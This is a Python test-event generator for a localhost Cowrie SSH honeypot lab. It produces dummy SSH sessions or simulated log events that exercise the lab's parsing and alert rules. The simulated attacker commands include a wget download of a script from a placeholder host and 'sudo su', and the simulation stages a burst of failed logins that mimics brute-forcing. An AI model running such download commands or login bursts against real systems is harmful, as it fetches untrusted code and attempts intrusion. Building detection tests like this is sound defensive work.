"""Lab test-event generator.  LOCALHOST ONLY.

Two modes:
  live      Opens real SSH connections to the Cowrie honeypot on 127.0.0.1 using
            DUMMY credentials and a fixed list of harmless commands.
  simulate  Inserts clearly-labelled SIMULATED events (origin = 'simulation').
            No network traffic happens. Fake IPs come from the reserved
            documentation ranges (192.0.2.x, 198.51.100.x, 203.0.113.x).

Usage:
  python -m backend.test_generator live --sessions 3
  python -m backend.test_generator simulate --sessions 25
"""
import argparse
import json
import random
import socket
import time
import uuid
from datetime import datetime, timedelta, timezone

from backend import config, database
from backend.parser import parse_line

ALLOWED_HOST = "127.0.0.1"
MAX_LIVE_SESSIONS = 20          # per run
MAX_SIM_SESSIONS = 200          # per run
MIN_DELAY_SECONDS = 0.5         # pause between SSH sessions (rate limit)

DUMMY_USERS = ["admin", "test", "guest", "student", "labuser", "demo", "oracle", "ubuntu"]
DUMMY_PASSWORD_OK = "lab-dummy-pass"     # accepted by the lab userdb.txt
DUMMY_PASSWORD_BAD = "labfail"           # rejected by the lab userdb.txt
SAFE_COMMANDS = ["whoami", "id", "uname -a", "pwd", "ls", "ls -la", "hostname", "uptime",
                 "echo hello", "date", "cat /etc/hostname", "ifconfig"]


class LabModeError(Exception):
    """Raised when something would leave the local lab."""


class CowrieUnreachable(Exception):
    """Raised when the honeypot is not listening on localhost."""


def assert_local_target(host):
    if host != ALLOWED_HOST:
        raise LabModeError(f"Refusing target '{host}'. This tool only talks to {ALLOWED_HOST}.")


def lab_banner(port=None):
    return (f"LOCAL LAB MODE - target is {ALLOWED_HOST}:{port or config.cowrie_port()} only. "
            "Dummy credentials and harmless commands are used.")


def honeypot_reachable(port=None, timeout=0.5):
    try:
        with socket.create_connection((ALLOWED_HOST, port or config.cowrie_port()), timeout=timeout):
            return True
    except OSError:
        return False


def run_live_test(sessions=3, commands_per_session=4, port=None, delay=1.0, progress=None):
    """Generate real SSH activity against the local Cowrie container."""
    host, port = ALLOWED_HOST, port or config.cowrie_port()
    assert_local_target(host)
    sessions = max(1, min(int(sessions), MAX_LIVE_SESSIONS))
    commands_per_session = max(0, min(int(commands_per_session), 10))
    delay = max(float(delay), MIN_DELAY_SECONDS)

    if not honeypot_reachable(port):
        raise CowrieUnreachable(
            f"Nothing is listening on {host}:{port}. Start the honeypot with 'docker compose up -d'.")
    try:
        import paramiko
    except ImportError as exc:
        raise RuntimeError("paramiko is not installed. Run: pip install -r requirements.txt") from exc

    summary = {"sessions": 0, "login_success": 0, "login_failed": 0, "commands": 0, "errors": []}
    for i in range(sessions):
        if i:
            time.sleep(delay)  # rate limit
        user = random.choice(DUMMY_USERS)
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())  # lab honeypot on localhost
        try:
            # First a wrong dummy password (appears as a failed login)...
            try:
                client.connect(host, port=port, username=user, password=DUMMY_PASSWORD_BAD,
                               timeout=5, banner_timeout=10, auth_timeout=10,
                               allow_agent=False, look_for_keys=False)
                summary["login_success"] += 1  # honeypot accepted it anyway
            except paramiko.AuthenticationException:
                summary["login_failed"] += 1
                client.close()
                client = paramiko.SSHClient()
                client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                client.connect(host, port=port, username=user, password=DUMMY_PASSWORD_OK,
                               timeout=5, banner_timeout=10, auth_timeout=10,
                               allow_agent=False, look_for_keys=False)
                summary["login_success"] += 1
            # ...then harmless commands from the fixed allow-list.
            channel = client.invoke_shell()
            time.sleep(0.5)
            for command in random.sample(SAFE_COMMANDS, min(commands_per_session, len(SAFE_COMMANDS))):
                channel.send(command + "\n")
                time.sleep(0.4)
                summary["commands"] += 1
                if channel.recv_ready():
                    channel.recv(4096)  # discard output
            channel.send("exit\n")
            time.sleep(0.3)
            summary["sessions"] += 1
        except (paramiko.SSHException, OSError, EOFError) as exc:
            summary["errors"].append(f"session {i + 1}: {exc}")
        finally:
            client.close()
        if progress:
            progress((i + 1) / sessions)
    return summary


# ----------------------------------------------------------------- simulation
def _cowrie_line(event_id, when, session, ip, **extra):
    record = {"eventid": event_id, "timestamp": when.strftime("%Y-%m-%dT%H:%M:%S.%fZ"),
              "session": session, "src_ip": ip, "sensor": "simulation"}
    record.update(extra)
    return json.dumps(record)


def _simulated_session(rng, ip, start, users, login_results, commands):
    session = uuid.UUID(int=rng.getrandbits(128)).hex[:12]
    t = start
    lines = [_cowrie_line("cowrie.session.connect", t, session, ip, src_port=rng.randint(40000, 60000),
                          dst_port=2222, protocol="ssh", message="simulated connection"),
             ]
    t += timedelta(seconds=1)
    lines.append(_cowrie_line("cowrie.client.version", t, session, ip,
                              version=rng.choice(["SSH-2.0-OpenSSH_9.6", "SSH-2.0-libssh_0.10", "SSH-2.0-Go"])))
    logged_in = False
    for user, ok in zip(users, login_results):
        t += timedelta(seconds=rng.randint(1, 3))
        event = "cowrie.login.success" if ok else "cowrie.login.failed"
        # a fake password is included on purpose: the parser must drop it
        lines.append(_cowrie_line(event, t, session, ip, username=user, password="sim-dummy",
                                  message=f"login attempt [{user}/sim-dummy]"))
        logged_in = logged_in or ok
    if logged_in:
        for command in commands:
            t += timedelta(seconds=rng.randint(1, 5))
            lines.append(_cowrie_line("cowrie.command.input", t, session, ip, input=command,
                                      message=f"CMD: {command}"))
    t += timedelta(seconds=rng.randint(1, 5))
    lines.append(_cowrie_line("cowrie.session.closed", t, session, ip,
                              duration=round((t - start).total_seconds(), 1)))
    return lines


def simulate_events(conn, sessions=25, include_burst=True, seed=None):
    """Insert SIMULATED events (origin='simulation'). Returns number of new rows."""
    sessions = max(1, min(int(sessions), MAX_SIM_SESSIONS))
    rng = random.Random(seed)
    now = datetime.now(timezone.utc)
    ips = [f"192.0.2.{n}" for n in (11, 25, 77)] + [f"198.51.100.{n}" for n in (8, 42)] + \
          [f"203.0.113.{n}" for n in (5, 99)]
    lines = []
    for _ in range(sessions):
        start = now - timedelta(minutes=rng.randint(15, 360))
        n_logins = rng.randint(1, 3)
        users = [rng.choice(DUMMY_USERS + ["root"]) for _ in range(n_logins)]
        results = [False] * (n_logins - 1) + [rng.random() < 0.6]
        commands = rng.sample(SAFE_COMMANDS + ["wget http://example.invalid/x.sh", "sudo su"], rng.randint(1, 5))
        lines += _simulated_session(rng, rng.choice(ips), start, users, results, commands)
    if include_burst:  # one noisy source so that the alert rules have something to find
        burst_ip, burst_start = "203.0.113.50", now - timedelta(minutes=8)
        names = ["root", "admin", "test", "oracle", "ubuntu", "guest"]
        for k in range(14):
            lines += _simulated_session(rng, burst_ip, burst_start + timedelta(seconds=k * 4),
                                        [names[k % len(names)]], [False], [])
    events = [parse_line(line, origin="simulation") for line in lines]
    return database.insert_events(conn, events)


def main():
    parser = argparse.ArgumentParser(description="Local lab test-event generator (127.0.0.1 only)")
    sub = parser.add_subparsers(dest="mode", required=True)
    live = sub.add_parser("live", help="real SSH sessions against local Cowrie")
    live.add_argument("--sessions", type=int, default=3)
    live.add_argument("--commands", type=int, default=4)
    sim = sub.add_parser("simulate", help="insert simulated sample events (no network)")
    sim.add_argument("--sessions", type=int, default=25)
    args = parser.parse_args()

    print(lab_banner())
    if args.mode == "live":
        try:
            print(run_live_test(args.sessions, args.commands))
        except CowrieUnreachable as exc:
            print(f"ERROR: {exc}")
            raise SystemExit(1)
        print("Now run the ingestion service (or click 'Ingest now' in the dashboard).")
    else:
        conn = database.connect()
        print(f"Inserted {simulate_events(conn, args.sessions)} SIMULATED events (origin='simulation').")
        conn.close()


if __name__ == "__main__":
    main()
